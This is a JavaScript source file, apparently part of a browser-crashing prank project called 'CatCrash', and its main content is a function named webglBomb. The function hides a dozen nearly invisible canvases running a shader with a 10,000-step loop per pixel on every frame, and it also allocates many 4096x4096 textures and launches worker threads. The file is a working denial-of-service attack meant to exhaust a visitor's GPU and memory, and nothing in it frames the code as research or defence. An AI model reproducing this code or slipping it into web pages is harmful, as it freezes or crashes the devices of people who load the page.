(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    const VERT = 'attribute vec2 p;void main(){gl_Position=vec4(p,0,1);}';
    const FRAG = [
        'precision highp float;',
        'void main(){',
        '  vec4 c = vec4(0.0);',
        '  for (int i = 0; i < 10000; i++) {',
        '    c += sin(gl_FragCoord.x * gl_FragCoord.y + float(i)) * cos(gl_FragCoord.y - float(i));',
        '  }',
        '  gl_FragColor = vec4(c.xyz * 0.0001, 1.0);',
        '}'
    ].join('\n');

    function compile(gl, type, src) {
        const s = gl.createShader(type);
        gl.shaderSource(s, src);
        gl.compileShader(s);
        return s;
    }

    function build(gl) {
        const vs = compile(gl, gl.VERTEX_SHADER, VERT);
        const fs = compile(gl, gl.FRAGMENT_SHADER, FRAG);
        const pr = gl.createProgram();
        gl.attachShader(pr, vs);
        gl.attachShader(pr, fs);
        gl.linkProgram(pr);
        gl.useProgram(pr);

        const b = gl.createBuffer();
        gl.bindBuffer(gl.ARRAY_BUFFER, b);
        gl.bufferData(gl.ARRAY_BUFFER, new Float32Array([-1, -1, 1, -1, -1, 1, 1, 1]), gl.STATIC_DRAW);
        const pa = gl.getAttribLocation(pr, 'p');
        gl.enableVertexAttribArray(pa);
        gl.vertexAttribPointer(pa, 2, gl.FLOAT, false, 0, 0);
        return pr;
    }

    function bigTexture(gl) {
        const tex = gl.createTexture();
        gl.bindTexture(gl.TEXTURE_2D, tex);
        gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 4096, 4096, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
        return tex;
    }

    CC.webglBomb = function () {
        const hold = [];
        CC._gl = hold;

        for (let i = 0; i < 12; i++) {
            CC.try(function () {
                const c = document.createElement('canvas');
                c.width = 1280;
                c.height = 720;
                c.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
                document.body.appendChild(c);

                const gl = c.getContext('webgl2', { antialias: false, powerPreference: 'high-performance' })
                    || c.getContext('webgl', { antialias: false, powerPreference: 'high-performance' });
                if (!gl) return;

                build(gl);
                hold.push({ gl: gl, canvas: c, tex: bigTexture(gl) });

                for (let q = 0; q < 32; q++) {
                    CC.try(function () {
                        gl.viewport(0, 0, c.width, c.height);
                        gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4);
                    });
                }

                const draw = function () {
                    CC.try(function () {
                        gl.viewport(0, 0, c.width, c.height);
                        gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4);
                    });
                    requestAnimationFrame(draw);
                };
                requestAnimationFrame(draw);
            });
        }

        for (let i = 0; i < 64; i++) {
            CC.try(function () {
                const c = document.createElement('canvas');
                c.width = 64;
                c.height = 64;
                const gl = c.getContext('webgl2') || c.getContext('webgl');
                if (!gl) return;
                const texes = [];
                for (let t = 0; t < 4; t++) texes.push(bigTexture(gl));
                hold.push({ gl: gl, canvas: c, tex: texes });
            });
        }

        CC._glWorkers = [];
        for (let i = 0; i < 4; i++) {
            CC.try(function () {
                const w = new Worker('js/webgl-worker.js?v=2.2.2');
                w.postMessage('go');
                CC._glWorkers.push(w);
            });
        }
    };
})();
